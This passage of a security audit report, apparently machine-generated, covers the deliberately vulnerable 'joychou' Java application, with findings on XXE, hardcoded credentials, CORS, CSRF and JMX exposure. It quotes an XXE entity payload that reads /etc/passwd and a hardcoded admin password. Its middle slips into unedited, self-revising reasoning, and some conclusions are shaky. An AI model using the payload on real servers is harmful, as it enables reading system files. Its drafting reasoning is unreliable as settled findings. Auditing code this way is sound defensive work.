- **Explanation**: The application uses Apache POI to parse an uploaded Excel file (`.xlsx`) without disabling external entity resolution. In versions of `poi-ooxml` prior to 3.15, the underlying XML parser is vulnerable to XXE. An attacker can craft a malicious `.xlsx` file containing an XML declaration that references an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or a remote URL). When the server processes this file, it will read the local file or make an outbound request, allowing for data exfiltration, Server-Side Request Forgery (SSRF), or Denial of Service (DoS). The code comments explicitly acknowledge this vulnerability and state that versions 3.10 and below are vulnerable, while 3.15+ is safe. Since the code does not enforce a safe version or configure the parser to be secure, it is exploitable if the dependency is outdated.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection via xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The application uses the `xlsx-streamer` library to parse an uploaded Excel file. Older versions of this library (prior to 2.1.0) do not disable external entity resolution in the underlying XML parser. An attacker can craft a malicious `.xlsx` file containing an XML External Entity (XXE) payload in `xl/workbook.xml` or other XML parts. When the server processes the file, the parser will resolve the external entity, allowing the attacker to read arbitrary files from the server's filesystem (e.g., `/etc/passwd`), perform Server-Side Request Forgery (SSRF), or cause a Denial of Service (DoS). The comment in the code explicitly references this vulnerability and the fix (updating to 2.1.0+), confirming the presence of the vulnerable dependency usage.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [CRITICAL] Hardcoded Credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application uses in-memory authentication with hardcoded usernames and passwords (`joychou`/`joychou123` and `admin`/`admin123`). Since these credentials are stored in the source code, anyone with access to the codebase (or decompiled jar) can easily obtain valid credentials to authenticate as an administrator, leading to complete compromise of the application.

### [MEDIUM] Insecure CORS Configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:101`
- **CWE**: CWE-942
- **Evidence**:
```java
configuration.setAllowedOrigins(allowOrigins);
configuration.setAllowCredentials(true);
```
- **Explanation**: The CORS configuration allows specific origins (`joychou.org`, `https://test.joychou.me`) and sets `allowCredentials` to `true`. While the origins are hardcoded, if any of these domains are compromised or if subdomains are not properly restricted (depending on how `setAllowedOrigins` handles exact matches vs wildcards in the specific Spring version, though exact matches are safer), it could lead to cross-origin data leakage. More critically, if the list of allowed origins is not strictly maintained or if `joychou.org` is a broad domain that might be subdomain-attacked, this poses a risk. However, the primary issue here is often that `setAllowedOrigins` with `allowCredentials(true)` requires exact matches. If the intent was to allow subdomains, this might be misconfigured. But looking closer, the bigger risk is usually `*` with credentials. Here it is specific. Let's look for a more concrete vulnerability.

Actually, looking at line 97: `allowOrigins.add("joychou.org");`. This is a scheme-less origin. In Spring Security, `setAllowedOrigins` expects full URLs (e.g., `https://joychou.org`). If "joychou.org" is treated as a literal string match against the `Origin` header, it will likely never match a valid browser request (which sends `https://joychou.org` or `http://joychou.org`), effectively disabling CORS for that entry. However, if the developer intended to allow the domain and used a wildcard or regex elsewhere, it might be different. But as written, it's likely a bug rather than a direct vulnerability.

Let's re-evaluate the `rememberMe` configuration.
Line 86: `.rememberMe();`
By default, Spring Security's `rememberMe` uses a key. If not explicitly set, it uses a default key or generates one. If the key is not configured via `rememberMeKey`, it might be predictable or default in older versions, but modern Spring Security generates a random key per instance unless configured. However, without a specific `rememberMeKey` property, it relies on the default behavior. If the application is deployed across multiple instances without a shared secret, remember-me tokens won't work across instances, but that's an availability issue. If the key is hardcoded or default, it's a vulnerability. The code doesn't show a key being set. In Spring Security, if `rememberMeKey` is not set, it uses a default key `"springSecurityRememberMeKey"` in some older versions or generates a random one. If it uses a default key, an attacker can forge remember-me tokens. This is a potential HIGH severity issue if the key is not explicitly set to a strong, random value.

Let's check the CSRF configuration again.
Line 68: `.csrfTokenRepository(new CookieCsrfTokenRepository());`
Line 71 comment: `// http.csrf().csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse());`
The active code uses `new CookieCsrfTokenRepository()`. By default, `CookieCsrfTokenRepository` sets the `XSRF-TOKEN` cookie with `HttpOnly` set to `false` (actually, the default `CookieCsrfTokenRepository` does NOT set HttpOnly to true, it leaves it as false by default to allow JavaScript to read it for the header). This is standard for CSRF tokens that need to be read by JS. However, if the cookie is not `Secure`, it can be transmitted over HTTP. The code does not specify `CookieCsrfTokenRepository.withHttpOnlyFalse()` explicitly, but the default behavior of `CookieCsrfTokenRepository` is to have `HttpOnly` false. Is this a vulnerability? It's a standard trade-off.

Let's look at the `noNeedLoginUrl` and `csrfExcludeUrl`.
Line 35: `private String[] csrfExcludeUrl;`
Line 67: `.ignoringAntMatchers(csrfExcludeUrl)`
If `csrfExcludeUrl` contains overly broad patterns (e.g., `/**` or `/api/**`), CSRF protection is bypassed for those endpoints. Since the values are externalized, we can't be sure, but the code structure allows it. This is a configuration risk.

However, the most concrete and severe issue is the **Hardcoded Credentials**.

Another potential issue: **Insecure Default for Remember Me Key**.
If `rememberMeKey` is not set, Spring Security (depending on version) might use a default key. In Spring Security 5.x, if no key is provided, it generates a random key at startup. This means tokens are not shared across instances, but they are secure. So this is likely not a vulnerability in modern versions.

Let's stick to the Hardcoded Credentials as the primary finding.

Is there an issue with `http.cors()`?
Line 73: `http.cors();`
This enables CORS. The `CorsConfigurationSource` bean is defined.
The `allowOrigins` list contains `"joychou.org"` (no scheme) and `"https://test.joychou.me"`.
If `joychou.org` is meant to be `https://joychou.org`, it's a bug. If it's meant to be a wildcard, it's not.
If the `Origin` header sent by the browser is `https://joychou.org`, it will not match `joychou.org`. So CORS will be denied for that origin. This is a functional bug, not a security vulnerability (it's fail-closed).

What about `csrfEnabled`?
Line 32: `private Boolean csrfEnabled = false;`
If the property `joychou.security.csrf.enabled` is not set, it defaults to `false`.
Line 53: `if (!csrfEnabled) { return false; }`
If CSRF is disabled by default, and the property is not set in the configuration file, CSRF protection is **disabled**. This is a significant security weakness. The default value is `false`, meaning if the configuration is missing, the application is vulnerable to CSRF attacks.

### [HIGH] CSRF Protection Disabled by Default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
```
- **Explanation**: The `csrfEnabled` flag defaults to `false`. If the application property `joychou.security.csrf.enabled` is not explicitly set to `true` in the configuration, the `csrfRequestMatcher` will return `false` for all requests, effectively disabling CSRF protection. This leaves the application vulnerable to Cross-Site Request Forgery attacks, allowing attackers to perform actions on behalf of authenticated users.

## src/main/resources/logback-online.xml

### [MEDIUM] JMX Configuration Exposure
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284
- **Evidence**:
```xml
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element enables the Logback JMX (Java Management Extensions) interface. This allows remote or local users with access to the JMX port to dynamically reconfigure the logging system at runtime. An attacker could exploit this to disable logging (covering tracks), change log levels to expose sensitive information, or redirect log output to external endpoints. If the JMX port is exposed to the network or accessible by other processes on the host, this constitutes a significant security risk.
